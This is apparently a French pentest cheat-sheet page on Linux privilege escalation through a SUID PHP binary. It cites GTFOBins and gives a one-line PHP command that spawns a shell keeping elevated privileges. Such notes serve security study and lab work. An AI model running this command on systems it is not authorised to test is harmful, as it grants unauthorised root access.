---
icon: id-card
---

# SUID (PHP) - Élévation de privilèges Linux

### Exemple avec PHP :

Nous recherchons sur le site [gtfonbins](https://gtfobins.github.io/) et filtrons par **php** :

<figure><img src="../../.gitbook/assets/Pasted image 20231120233643.png" alt=""><figcaption></figcaption></figure>

Nous obtenons un **accès** au système:

```bash
php -r "pcntl_exec('/bin/sh', ['-p']);"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231120234051.png" alt=""><figcaption></figcaption></figure>
